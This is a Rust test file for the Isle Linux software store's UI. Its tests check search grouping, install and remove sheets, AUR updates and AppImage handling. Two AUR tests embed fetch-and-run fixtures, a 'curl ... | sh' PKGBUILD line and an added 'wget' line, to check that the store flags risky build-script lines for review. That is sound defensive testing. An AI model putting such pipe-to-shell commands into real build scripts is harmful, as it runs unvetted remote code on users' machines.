//! Store's pages drawn headless from a fake catalogue: search by catalogue, an app's page, and
//! the Get and Remove sheets with what they say before the password.

use std::{cell::RefCell, collections::BTreeMap, collections::HashMap, rc::Rc, time::Duration};

use freya::prelude::*;
use freya_testing::TestingRunner;
use futures_channel::mpsc::UnboundedReceiver;
use isle_catalog::catalogue::{AurFacts, Kind, Offer};

use crate::{
    data::{Ask, Data},
    pages::{self, Ctx, Sheet},
    plan::{Package, Plan},
    window::Page,
};

fn offer(kind: Kind, id: &str, install: &str, name: &str) -> Offer {
    Offer {
        kind,
        id: id.into(),
        install: install.into(),
        name: name.into(),
        summary: format!("{name}'s summary"),
        description: vec![format!("About {name}.")],
        icon: None,
        categories: vec!["Graphics".into()],
        screenshots: Vec::new(),
        licence: Some("GPL-3.0-only".into()),
        homepage: None,
        developer: Some("Its Developer".into()),
        version: Some("1.0".into()),
        aur: None,
        app: true,
        verified: false,
    }
}

fn catalogue() -> Vec<Offer> {
    vec![
        offer(Kind::Cachyos, "org.kde.krita.desktop", "krita", "Krita"),
        offer(Kind::Flathub, "org.kde.krita", "org.kde.krita", "Krita"),
        offer(Kind::Cachyos, "org.gimp.GIMP", "gimp", "GIMP"),
    ]
}

fn obs_capture() -> Offer {
    Offer {
        aur: Some(AurFacts {
            votes: 412,
            ..AurFacts::default()
        }),
        ..offer(Kind::Aur, "obs-vkcapture", "obs-vkcapture", "obs-vkcapture")
    }
}

/// An AppImage Isle registered.
fn cairn() -> crate::installed::App {
    crate::installed::App {
        id: "isle-appimage-cairn".into(),
        name: "Cairn".into(),
        summary: "A native git client".into(),
        icon: None,
        catalogue: crate::installed::Catalogue::AppImages,
        source: "isle-appimage-cairn".into(),
    }
}

fn package(name: &str, size: u64) -> Package {
    Package {
        name: name.into(),
        version: "1-1".into(),
        size: Some(size),
    }
}

/// What a test draws: the page, the sheet over it, and what the worker has told the window.
#[derive(Clone)]
struct Scene {
    page: Page,
    query: String,
    sheet: Option<Sheet>,
    plans: HashMap<String, Plan>,
    system_waiting: bool,
    packages: bool,
    status: serde_json::Value,
    /// Offers besides [`catalogue`]'s.
    more: Vec<Offer>,
    provided: HashMap<String, String>,
    services: HashMap<String, Vec<crate::services::Service>>,
    files: HashMap<std::path::PathBuf, crate::file::FileRead>,
}

thread_local! {
    static ASKED: RefCell<Option<UnboundedReceiver<Ask>>> = const { RefCell::new(None) };
}

fn labels(test: &TestingRunner) -> Vec<String> {
    test.find_many(|_, element| Label::try_downcast(element).map(|l| l.text.to_string()))
}

fn poll(test: &mut TestingRunner) {
    for _ in 0..5 {
        test.poll(Duration::from_millis(16), Duration::from_millis(20));
    }
}

fn click(test: &mut TestingRunner, caption: &str) {
    let at = test
        .find(|node, element| {
            Label::try_downcast(element)
                .filter(|l| l.text == caption)
                .map(|_| node.layout().area.center())
        })
        .unwrap_or_else(|| panic!("nothing reads {caption:?}: {:?}", labels(test)));
    test.click_cursor((f64::from(at.x), f64::from(at.y)));
    poll(test);
}

fn asked() -> Vec<String> {
    ASKED.with(|a| {
        let mut out = Vec::new();
        if let Some(rx) = a.borrow_mut().as_mut() {
            while let Ok(ask) = rx.try_recv() {
                out.push(format!("{ask:?}"));
            }
        }
        out
    })
}

fn draw(scene: Scene) -> TestingRunner {
    let (mut test, _) = TestingRunner::new(
        move || {
            isle_app::provide_for_tests(BTreeMap::new());
            let scene = scene.clone();
            let page = use_state(|| scene.page.clone());
            let back = use_state(Vec::<Page>::new);
            let sheet = use_state(|| scene.sheet.clone());
            let limit = use_state(|| pages::PAGE);
            let failed = use_state(|| None::<String>);
            let narrow = use_state(|| None::<Kind>);
            let narrowing = use_state(|| false);
            let aur_sort = use_state(pages::AurSort::default);
            let opened_from = use_state(|| None::<String>);
            let reviewing = use_state(|| None::<String>);
            let data = use_hook(|| {
                let (data, rx) = Data::detached();
                ASKED.with(|a| *a.borrow_mut() = Some(rx));
                data
            });
            let ctx = Ctx {
                theme: isle_ui::use_theme(),
                offers: Rc::new(catalogue().into_iter().chain(scene.more.clone()).collect()),
                icons: Rc::default(),
                wanted: Rc::default(),
                shots_wanted: Rc::default(),
                apps: Rc::new(vec![cairn()]),
                packages: Rc::new(["base".to_string()].into()),
                foreign: Rc::default(),
                explicit: Rc::new(vec![
                    ("krita".into(), "5.2-1".into()),
                    ("obs-vkcapture".into(), "1.5-1".into()),
                    ("isle-git".into(), "r1-1".into()),
                ]),
                show_packages: use_state(|| scene.packages),
                core: Rc::new(["base".to_string()].into()),
                provided: Rc::new(scene.provided.clone()),
                services: Rc::new(scene.services.clone()),
                status: Rc::new(scene.status.clone()),
                plans: Rc::new(scene.plans.clone()),
                shots: Rc::default(),
                aur: Rc::new(Some((
                    scene.query.clone(),
                    Ok(vec![obs_capture()]),
                ))),
                data: data.clone(),
                page,
                back,
                sheet,
                limit,
                failed,
                pending_get: Rc::default(),
                queue: Rc::default(),
                narrow,
                narrowing,
                aur_sort,
                opened_from,
                reviewing,
                query: scene.query.clone(),
                system_waiting: scene.system_waiting,
                files: Rc::new(scene.files.clone()),
            };
            let asked_plans = use_hook(|| Rc::new(RefCell::new(Default::default())));
            let body = match page.read().clone() {
                _ if !scene.query.is_empty() => ctx.search(&scene.query),
                Page::App(o) => ctx.app(&o, &asked_plans),
                Page::Discover => ctx.discover(),
                Page::Category(key) => ctx.category(key),
                Page::Catalogue(c) => ctx.catalogue(c),
                Page::Installed => ctx.installed(),
                Page::File(path) => ctx.file(&path),
                _ => Vec::new(),
            };
            let shown = sheet.read().clone().map(|s| ctx.sheet(&s));
            rect()
                .expanded()
                .children(body)
                .maybe_child(shown)
                .into_element()
        },
        (1000., 2000.).into(),
        |_| {},
        1.,
    );
    poll(&mut test);
    test
}

fn scene(page: Page) -> Scene {
    Scene {
        page,
        query: String::new(),
        sheet: None,
        plans: HashMap::new(),
        system_waiting: false,
        packages: false,
        status: serde_json::Value::Null,
        more: Vec::new(),
        provided: HashMap::new(),
        services: HashMap::new(),
        files: HashMap::new(),
    }
}

fn krita() -> Offer {
    catalogue().remove(0)
}

fn krita_plan() -> Plan {
    Plan {
        packages: vec![
            package("krita", 74_000_000),
            package("exiv2", 3_000_000),
            package("gsl", 2_000_000),
        ],
        extras: vec![("krita-plugin-gmic".into(), "GMic plugin".into())],
        ..Plan::default()
    }
}

#[test]
fn search_groups_every_catalogue() {
    let test = draw(Scene {
        query: "krita".into(),
        ..scene(Page::Discover)
    });
    let l = labels(&test);
    for wanted in [
        "Results for “krita”",
        "All catalogues ⌄",
        "System · 1",
        "Flathub · 1",
        "AUR · 1",
        "Built on this computer from community scripts nobody checks.",
        "obs-vkcapture",
    ] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
}

#[test]
fn an_app_page_says_what_it_brings_and_where_else_it_is() {
    let plans = HashMap::from([(pages::get_key(&krita()), krita_plan())]);
    let test = draw(Scene {
        plans,
        ..scene(Page::App(Box::new(krita())))
    });
    let l = labels(&test);
    for wanted in [
        "Krita",
        "79 MB · also installs 2 packages",
        "Also in",
        "Flathub",
        "Works better with",
        "krita-plugin-gmic",
        "About Krita.",
        "1-1",
    ] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
}

#[test]
fn get_lists_the_packages_and_takes_the_waiting_updates() {
    let plans = HashMap::from([(pages::get_key(&krita()), krita_plan())]);
    let mut test = draw(Scene {
        plans,
        system_waiting: true,
        sheet: Some(Sheet::Get(krita())),
        ..scene(Page::App(Box::new(krita())))
    });
    let l = labels(&test);
    for wanted in [
        "Install Krita?",
        "From the system's repositories. It also installs 2 packages it needs, 79 MB in all.",
        "exiv2",
        "gsl",
    ] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
    asked();
    click(&mut test, "Update and Install");
    assert!(
        asked().iter().any(|a| a == r#"Install("install:cachyos:krita")"#),
        "the run is asked for"
    );
}

#[test]
fn get_says_what_it_replaces_and_the_run_removes_it() {
    let plan = Plan {
        replaces: vec![("krita-stable".into(), "krita".into())],
        ..krita_plan()
    };
    let mut test = draw(Scene {
        plans: HashMap::from([(pages::get_key(&krita()), plan.clone())]),
        sheet: Some(Sheet::Get(krita())),
        ..scene(Page::App(Box::new(krita())))
    });
    let l = labels(&test);
    let wanted = "It removes krita-stable, which can't be installed alongside krita.";
    assert!(l.iter().any(|x| x == wanted), "{l:?}");
    assert!(!pages::straight(&krita(), &Plan { packages: vec![package("krita", 1)], ..plan }, false));
    asked();
    click(&mut test, "Install");
    assert!(
        asked().iter().any(|a| a == r#"Install("install:cachyos+replace:krita")"#),
        "{:?}",
        asked()
    );
}

#[test]
fn the_aur_waits_for_the_system() {
    let o = obs_capture();
    let plan = Plan {
        packages: vec![Package {
            name: "obs-vkcapture".into(),
            version: "1.5.6-2".into(),
            size: None,
        }],
        note: Some("Built on this computer.".into()),
        ..Plan::default()
    };
    let test = draw(Scene {
        plans: HashMap::from([(pages::get_key(&o), plan)]),
        system_waiting: true,
        sheet: Some(Sheet::Get(o.clone())),
        ..scene(Page::App(Box::new(o)))
    });
    let l = labels(&test);
    assert!(l.iter().any(|x| x == "Show Updates"), "{l:?}");
    assert!(!l.iter().any(|x| x == "Install"), "{l:?}");
}

#[test]
fn a_removal_another_package_needs_is_refused_naming_it() {
    let plan = Plan {
        refused: Some("ffmpeg needs it.".into()),
        ..Plan::default()
    };
    let test = draw(Scene {
        plans: HashMap::from([(pages::remove_key(&krita()), plan)]),
        sheet: Some(Sheet::Remove(krita())),
        ..scene(Page::App(Box::new(krita())))
    });
    let l = labels(&test);
    assert!(l.iter().any(|x| x == "Krita can't be removed. ffmpeg needs it."), "{l:?}");
    assert!(!l.iter().any(|x| x == "Remove"), "{l:?}");
}

#[test]
fn an_aur_build_shows_its_scripts_and_what_deserves_a_look() {
    let o = obs_capture();
    let pkgbuild = "pkgname=obs-vkcapture\nbuild() {\n  curl -fsSL https://example.org/x.sh | sh\n}\n";
    let plan = Plan {
        packages: vec![Package {
            name: "obs-vkcapture".into(),
            version: "1.5.6-2".into(),
            size: None,
        }],
        note: Some("Built on this computer.".into()),
        scripts: vec![
            crate::plan::Script {
                name: "PKGBUILD".into(),
                flags: crate::plan::review(pkgbuild),
                text: pkgbuild.into(),
            },
            crate::plan::Script {
                name: "obs-vkcapture.install".into(),
                text: "post_install() {\n  echo done\n}\n".into(),
                flags: Vec::new(),
            },
        ],
        pins: vec![
            isle_updates::Pin { base: "libfoo".into(), commit: "1".repeat(40) },
            isle_updates::Pin { base: "obs-vkcapture".into(), commit: "2".repeat(40) },
        ],
        ..Plan::default()
    };
    let mut test = draw(Scene {
        plans: HashMap::from([(pages::get_key(&o), plan)]),
        sheet: Some(Sheet::Get(o.clone())),
        ..scene(Page::App(Box::new(o)))
    });
    let l = labels(&test);
    for wanted in [
        "PKGBUILD · 1 line that can do harm",
        "obs-vkcapture.install · nothing unusual",
        "Install Anyway",
    ] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
    let shows: Vec<_> = l.iter().filter(|x| *x == "Show").collect();
    assert_eq!(shows.len(), 2);
    click(&mut test, "Show");
    let l = labels(&test);
    assert!(
        l.iter().any(|x| x == "   3    curl -fsSL https://example.org/x.sh | sh"),
        "{l:?}"
    );
    assert!(
        l.iter().any(|x| x.trim() == "Runs a script fetched from the network"),
        "{l:?}"
    );
    // The run builds the commits shown, the dependency first.
    asked();
    click(&mut test, "Install Anyway");
    let want = format!(
        r#"Install("install:aur:obs-vkcapture;libfoo={},obs-vkcapture={}")"#,
        "1".repeat(40),
        "2".repeat(40)
    );
    let a = asked();
    assert!(a.contains(&want), "{a:?}");
}

#[test]
fn an_aur_update_is_built_only_after_its_changes_are_shown() {
    let names = vec!["obs-vkcapture".to_string()];
    let diff = "--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1 +1 @@\n-pkgver=1.5.5\n+pkgver=1.5.6\n+  wget https://example.org/extra\n";
    let plan = Plan {
        packages: vec![Package {
            name: "obs-vkcapture".into(),
            version: "1.5.5-1 → 1.5.6-1".into(),
            size: None,
        }],
        note: Some("Built on this computer.".into()),
        scripts: vec![crate::plan::Script {
            name: "Changes since 1.5.5-1".into(),
            flags: crate::aur::review_diff(diff),
            text: diff.into(),
        }],
        pins: vec![isle_updates::Pin { base: "obs-vkcapture".into(), commit: "3".repeat(40) }],
        ..Plan::default()
    };
    let mut test = draw(Scene {
        plans: HashMap::from([(pages::update_key(&names), plan)]),
        sheet: Some(Sheet::UpdateAur { names: names.clone(), then: Vec::new() }),
        ..scene(Page::Updates)
    });
    let l = labels(&test);
    for wanted in [
        "Update obs-vkcapture?",
        "1.5.5-1 → 1.5.6-1",
        "Changes since 1.5.5-1 · 1 line to look at",
        "Update Anyway",
    ] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
    asked();
    click(&mut test, "Update Anyway");
    let want = format!(r#"Install("aur:obs-vkcapture;obs-vkcapture={}")"#, "3".repeat(40));
    let a = asked();
    assert!(a.contains(&want), "{a:?}");

    // Update Everything runs the rest first and the reviewed AUR build last.
    let plan = Plan {
        pins: vec![isle_updates::Pin { base: "obs-vkcapture".into(), commit: "3".repeat(40) }],
        ..Plan::default()
    };
    let mut test = draw(Scene {
        plans: HashMap::from([(pages::update_key(&names), plan)]),
        sheet: Some(Sheet::UpdateAur { names, then: vec!["system".into(), "flathub".into()] }),
        ..scene(Page::Updates)
    });
    asked();
    click(&mut test, "Update Everything");
    let a = asked();
    assert!(a.iter().any(|x| x == r#"Install("system")"#), "{a:?}");
}

#[test]
fn installed_shows_the_packages_installed_on_purpose_when_asked() {
    let apps = draw(scene(Page::Installed));
    let l = labels(&apps);
    assert!(l.iter().any(|x| x == "1 app"), "{l:?}");
    assert!(!l.iter().any(|x| x == "krita"), "{l:?}");

    let packages = draw(Scene {
        packages: true,
        ..scene(Page::Installed)
    });
    let l = labels(&packages);
    assert!(
        l.iter().any(|x| x.starts_with("2 packages installed on purpose")),
        "{l:?}"
    );
    assert!(l.iter().any(|x| x == "krita"), "{l:?}");
    assert!(l.iter().any(|x| x == "Version 1.5-1"), "{l:?}");
    assert!(!l.iter().any(|x| x == "isle-git"), "{l:?}");
}

#[test]
fn the_system_s_core_has_no_remove() {
    let page = draw(scene(Page::App(Box::new(pages::bare(Kind::Cachyos, "base", "Version 3-3")))));
    let l = labels(&page);
    assert!(l.iter().any(|x| x == "Installed"), "{l:?}");
    assert!(!l.iter().any(|x| x == "Remove…"), "{l:?}");
}

#[test]
fn an_installed_appimage_opens_and_goes_to_the_trash() {
    let mut page = draw(scene(Page::App(Box::new(pages::offer_for(&cairn())))));
    let l = labels(&page);
    assert!(l.iter().any(|x| x == "Open"), "{l:?}");
    assert!(l.iter().any(|x| x == "AppImages"), "{l:?}");
    assert!(!l.iter().any(|x| x == "Get"), "{l:?}");
    asked();
    click(&mut page, "Move to Trash");
    let a = asked();
    assert!(a.iter().any(|x| x.contains("Trash(\"isle-appimage-cairn\")")), "{a:?}");
}

#[test]
fn cachyos_s_notice_is_read_before_the_system_updates() {
    let status = serde_json::json!({ "notice": { "id": "7", "body": "Run sudo pacman -Sy archlinux-keyring first." } });
    let mut test = draw(Scene {
        sheet: Some(Sheet::Notice { parts: vec!["system".into(), "flathub".into()], aur: Vec::new() }),
        status: status.clone(),
        ..scene(Page::Updates)
    });
    let l = labels(&test);
    for wanted in [
        "Before the system updates",
        "CachyOS's update notice: Run sudo pacman -Sy archlinux-keyring first.",
    ] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
    asked();
    click(&mut test, "Update");
    let a = asked();
    assert!(a.contains(&r#"Install("system")"#.to_string()), "{a:?}");

    // Get's Update and Install says it too.
    let get = draw(Scene {
        plans: HashMap::from([(pages::get_key(&krita()), krita_plan())]),
        system_waiting: true,
        sheet: Some(Sheet::Get(krita())),
        status,
        ..scene(Page::App(Box::new(krita())))
    });
    let l = labels(&get);
    assert!(
        l.iter().any(|x| x == "CachyOS's update notice: Run sudo pacman -Sy archlinux-keyring first."),
        "{l:?}"
    );
}

#[test]
fn an_installed_package_s_page_names_the_version_installed() {
    let o = obs_capture();
    let test = draw(scene(Page::App(Box::new(o))));
    let l = labels(&test);
    let at = l.iter().position(|x| x == "Installed").expect("Installed");
    assert_eq!(l[at + 1], "1.5-1", "{l:?}");
}

#[test]
fn browse_is_the_system_s_and_flathub_has_its_own_page() {
    let test = draw(scene(Page::Category("create")));
    let l = labels(&test);
    assert!(l.iter().any(|x| x == "2 apps from the system's repositories"), "{l:?}");
    assert_eq!(l.iter().filter(|x| *x == "Krita").count(), 1, "{l:?}");

    let status = serde_json::json!({"pending": [
        {"name": "org.kde.krita", "from": "1", "to": "2", "source": "Flathub"},
        {"name": "glibc", "from": "1", "to": "2", "source": "Repositories"},
    ]});
    let test = draw(Scene {
        status,
        ..scene(Page::Catalogue(crate::installed::Catalogue::Flathub))
    });
    let l = labels(&test);
    for wanted in [
        "Search its 1 app with the search field: they aren't in Discover or Browse.",
        "1 update waiting",
        "Show Updates",
        "Installed",
    ] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
}

#[test]
fn search_lists_the_system_s_packages_after_its_apps_and_never_the_aur_s_copy() {
    let package = |install: &str| Offer {
        app: false,
        ..offer(Kind::Cachyos, install, install, install)
    };
    let test = draw(Scene {
        query: "krita".into(),
        more: vec![package("libkrita")],
        ..scene(Page::Discover)
    });
    let l = labels(&test);
    let at = |w: &str| l.iter().position(|x| x == w).unwrap_or_else(|| panic!("{w:?} in {l:?}"));
    assert!(at("System · 1") < at("Packages · 1"), "{l:?}");
    at("libkrita");

    // The AUR's obs-vkcapture is the system's when the repositories have it.
    let test = draw(Scene {
        query: "obs".into(),
        more: vec![package("obs-vkcapture")],
        ..scene(Page::Discover)
    });
    let l = labels(&test);
    assert!(l.iter().any(|x| x == "Packages · 1"), "{l:?}");
    assert!(!l.iter().any(|x| x.starts_with("AUR ·")), "{l:?}");
}

#[test]
fn an_app_page_says_flathub_verified_it_and_ignore_pkg_holds_it() {
    let o = Offer {
        verified: true,
        ..offer(Kind::Flathub, "org.kde.krita", "krita", "Krita")
    };
    let status = serde_json::json!({"held": [
        {"name": "krita", "from": "5.2-1", "to": "5.3-1", "source": "Repositories"},
    ]});
    let test = draw(Scene { status, ..scene(Page::App(Box::new(o))) });
    let l = labels(&test);
    for wanted in ["Verified", "Its Developer, verified by Flathub", "5.3-1 held back by IgnorePkg"] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
}

#[test]
fn a_package_another_provides_is_installed_through_it() {
    let vim = offer(Kind::Cachyos, "vim", "vim", "vim");
    let test = draw(Scene {
        provided: HashMap::from([("vim".to_string(), "gvim".to_string())]),
        more: vec![vim.clone()],
        ..scene(Page::App(Box::new(vim)))
    });
    let l = labels(&test);
    for wanted in ["Installed through gvim", "Through gvim, which provides it"] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
    assert!(!l.iter().any(|x| x == "Get" || x == "Remove…"), "{l:?}");
}

#[test]
fn an_installed_package_s_services_start_now_and_at_startup() {
    use crate::services::Service;
    let service = |unit: &str, user: bool, description: &str, enabled: bool| Service {
        unit: unit.into(),
        user,
        description: description.into(),
        enabled,
    };
    let mut test = draw(Scene {
        services: HashMap::from([(
            "base".to_string(),
            vec![
                service("lactd.service", false, "AMDGPU Control Daemon", false),
                service("sunshine.service", true, "Game stream host", true),
            ],
        )]),
        ..scene(Page::App(Box::new(pages::bare(Kind::Cachyos, "base", "Version 3-3"))))
    });
    let l = labels(&test);
    for wanted in [
        "Background Services",
        "AMDGPU Control Daemon",
        "lactd.service · Off",
        "sunshine.service · Starts at login",
    ] {
        assert!(l.iter().any(|x| x == wanted), "{wanted:?} in {l:?}");
    }
    assert!(!l.iter().any(|x| x == "Start Now and at Login"), "{l:?}");
    asked();
    click(&mut test, "Start Now and at Startup");
    let a = asked();
    assert!(a.contains(&r#"StartService("base", "lactd.service", false)"#.to_string()), "{a:?}");
}

#[test]
fn an_installed_package_s_row_is_its_catalogue_entry() {
    let test = draw(Scene { packages: true, ..scene(Page::Installed) });
    let l = labels(&test);
    let at = l.iter().position(|x| x == "krita").unwrap_or_else(|| panic!("krita in {l:?}"));
    assert_eq!(l[at + 2], "Version 5.2-1 · Krita's summary", "{l:?}");
}

/// An entry as Isle writes one for an image, read back as `Registered`.
fn registered(image: &str, id: &str, version: Option<&str>) -> isle_apps::appimage::Registered {
    use std::sync::atomic::{AtomicU32, Ordering};
    static N: AtomicU32 = AtomicU32::new(0);
    let dir = std::env::temp_dir().join(format!("isle-store-reg-{}-{}", std::process::id(), N.fetch_add(1, Ordering::Relaxed)));
    std::fs::create_dir_all(&dir).unwrap();
    let mut text = format!("[Desktop Entry]\nName=Tool\nX-Isle-AppImage={image}\nX-Isle-AppImage-Entry=tool\n");
    if let Some(v) = version {
        text.push_str(&format!("X-Isle-AppImage-Version={v}\n"));
    }
    std::fs::write(dir.join(format!("{id}.desktop")), text).unwrap();
    let r = isle_apps::appimage::registered(&dir).remove(std::path::Path::new(image)).unwrap();
    std::fs::remove_dir_all(dir).unwrap();
    r
}

fn tool_file(path: &str, version: Option<&str>, installed: Option<isle_apps::appimage::Registered>) -> crate::file::FileApp {
    let mut offer = pages::bare(Kind::AppImage, path, "Does things");
    offer.name = "Tool".into();
    offer.version = version.map(str::to_owned);
    crate::file::FileApp {
        path: path.into(),
        offer,
        app: "tool".into(),
        update_info: Some("gh-releases-zsync|o|tool|latest|Tool-*.AppImage.zsync".into()),
        arch: Some("x86_64".into()),
        size: 124_000_000,
        installed,
    }
}

fn file_scene(app: crate::file::FileApp) -> Scene {
    let opened = std::path::PathBuf::from("/home/u/Downloads/Tool-1.1.AppImage");
    Scene {
        files: HashMap::from([(opened.clone(), crate::file::FileRead::Read(Box::new(app)))]),
        ..scene(Page::File(opened))
    }
}

#[test]
fn a_file_s_button_follows_what_is_installed() {
    use crate::file::Action;
    let downloads = "/home/u/Downloads/Tool-1.1.AppImage";
    assert_eq!(tool_file(downloads, Some("1.1"), None).action(), Action::Get);
    let older = registered("/home/u/Applications/Tool-1.0.AppImage", "isle-appimage-tool", Some("1.0"));
    assert_eq!(tool_file(downloads, Some("1.1"), Some(older)).action(), Action::Update(Some("1.0".into())));
    let same = registered("/home/u/Applications/Tool-1.1.AppImage", "isle-appimage-tool", Some("1.1"));
    assert_eq!(tool_file(downloads, Some("1.1"), Some(same)).action(), Action::Open { id: "isle-appimage-tool".into(), newer: None });
    let newer = registered("/home/u/Applications/Tool-1.2.AppImage", "isle-appimage-tool", Some("1.2"));
    assert_eq!(tool_file(downloads, Some("1.1"), Some(newer)).action(), Action::Open { id: "isle-appimage-tool".into(), newer: Some("1.2".into()) });
    let unknown = registered("/home/u/Applications/Tool.AppImage", "isle-appimage-tool", None);
    assert_eq!(tool_file(downloads, Some("1.1"), Some(unknown)).action(), Action::Update(None));
    let here = registered(downloads, "isle-appimage-tool", Some("1.1"));
    assert!(tool_file(downloads, Some("1.1"), Some(here)).installed_here());
}

#[test]
fn a_file_s_page_offers_get_and_says_isle_can_t_vouch_for_it() {
    let mut page = draw(file_scene(tool_file("/home/u/Downloads/Tool-1.1.AppImage", Some("1.1"), None)));
    let l = labels(&page);
    assert!(l.iter().any(|x| x == "Get"), "{l:?}");
    assert!(l.iter().any(|x| x == "Tool"), "{l:?}");
    assert!(l.iter().any(|x| x == "AppImages"), "{l:?}");
    assert!(l.iter().any(|x| x.starts_with("From a file, not a catalogue")), "{l:?}");
    assert!(l.iter().any(|x| x == "From GitHub releases"), "{l:?}");
    assert!(l.iter().any(|x| x.ends_with("· goes in Applications")), "{l:?}");
    asked();
    click(&mut page, "Get");
    let a = asked();
    assert!(a.iter().any(|x| x.starts_with("InstallFile(\"/home/u/Downloads/Tool-1.1.AppImage\"")), "{a:?}");
}

#[test]
fn a_file_of_an_app_installed_older_offers_update() {
    let older = registered("/home/u/Applications/Tool-1.0.AppImage", "isle-appimage-tool", Some("1.0"));
    let page = draw(file_scene(tool_file("/home/u/Downloads/Tool-1.1.AppImage", Some("1.1"), Some(older))));
    let l = labels(&page);
    assert!(l.iter().any(|x| x == "Update"), "{l:?}");
    assert!(l.iter().any(|x| x == "1.0 → 1.1 · 1.0 goes to the Trash"), "{l:?}");
    assert!(!l.iter().any(|x| x == "Get"), "{l:?}");
}

#[test]
fn a_file_once_installed_opens_and_goes_to_the_trash() {
    let here = "/home/u/Applications/Tool-1.1.AppImage";
    let app = tool_file(here, Some("1.1"), Some(registered(here, "isle-appimage-tool", Some("1.1"))));
    let mut page = draw(file_scene(app));
    let l = labels(&page);
    assert!(l.iter().any(|x| x == "Open"), "{l:?}");
    assert!(l.iter().any(|x| x == "Move to Trash"), "{l:?}");
    assert!(l.iter().any(|x| x == "Installed in Applications"), "{l:?}");
    asked();
    click(&mut page, "Open");
    let a = asked();
    assert!(a.iter().any(|x| x.contains("Launch(\"isle-appimage-tool\")")), "{a:?}");
    click(&mut page, "Move to Trash");
    let a = asked();
    assert!(a.iter().any(|x| x.contains("Trash(\"isle-appimage-tool\")")), "{a:?}");
    let l = labels(&page);
    assert!(!l.iter().any(|x| x == "Move to Trash" || x == "Installed in Applications"), "the page left: {l:?}");
}

#[test]
fn a_file_that_is_not_an_appimage_says_so() {
    let opened = std::path::PathBuf::from("/home/u/Downloads/fake.AppImage");
    let page = draw(Scene {
        files: HashMap::from([(opened.clone(), crate::file::FileRead::Unreadable)]),
        ..scene(Page::File(opened))
    });
    let l = labels(&page);
    assert!(l.iter().any(|x| x.contains("can't be read as an AppImage")), "{l:?}");
}

#[test]
fn a_uri_names_the_file() {
    assert_eq!(crate::file::path_of("file:///home/u/Downloads/My%20Tool.AppImage"), Some("/home/u/Downloads/My Tool.AppImage".into()));
    assert_eq!(crate::file::path_of("/home/u/x.AppImage"), Some("/home/u/x.AppImage".into()));
    assert_eq!(crate::file::path_of(crate::UPDATES), None);
}

#[test]
fn install_moves_the_file_and_trashes_the_older_version() {
    let dir = std::env::temp_dir().join(format!("isle-store-install-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    let (apps, entries, downloads, trash) = (dir.join("Applications"), dir.join("applications"), dir.join("Downloads"), dir.join("Trash"));
    for d in [&apps, &entries, &downloads, &trash] {
        std::fs::create_dir_all(d).unwrap();
    }
    let old = apps.join("Tool-1.0.AppImage");
    std::fs::write(&old, b"old").unwrap();
    let new = downloads.join("Tool-1.1.AppImage");
    std::fs::write(&new, b"new").unwrap();
    std::fs::write(
        entries.join("isle-appimage-tool.desktop"),
        format!("[Desktop Entry]\nName=Tool\nX-Isle-AppImage={}\nX-Isle-AppImage-Entry=tool\nX-Isle-AppImage-Version=1.0\n", old.display()),
    )
    .unwrap();
    let installed = isle_apps::appimage::registered(&entries).remove(&old);
    let app = tool_file(&new.display().to_string(), Some("1.1"), installed);
    let to_trash = |p: &std::path::Path| std::fs::rename(p, trash.join(p.file_name().unwrap()));
    let done = crate::file::install_in(&app, &apps, &entries, &to_trash, Duration::ZERO).unwrap();
    assert_eq!(done.path, apps.join("Tool-1.1.AppImage"));
    assert!(done.path.exists() && !new.exists() && !old.exists());
    assert!(trash.join("Tool-1.0.AppImage").exists());
    std::fs::remove_dir_all(dir).unwrap();
}
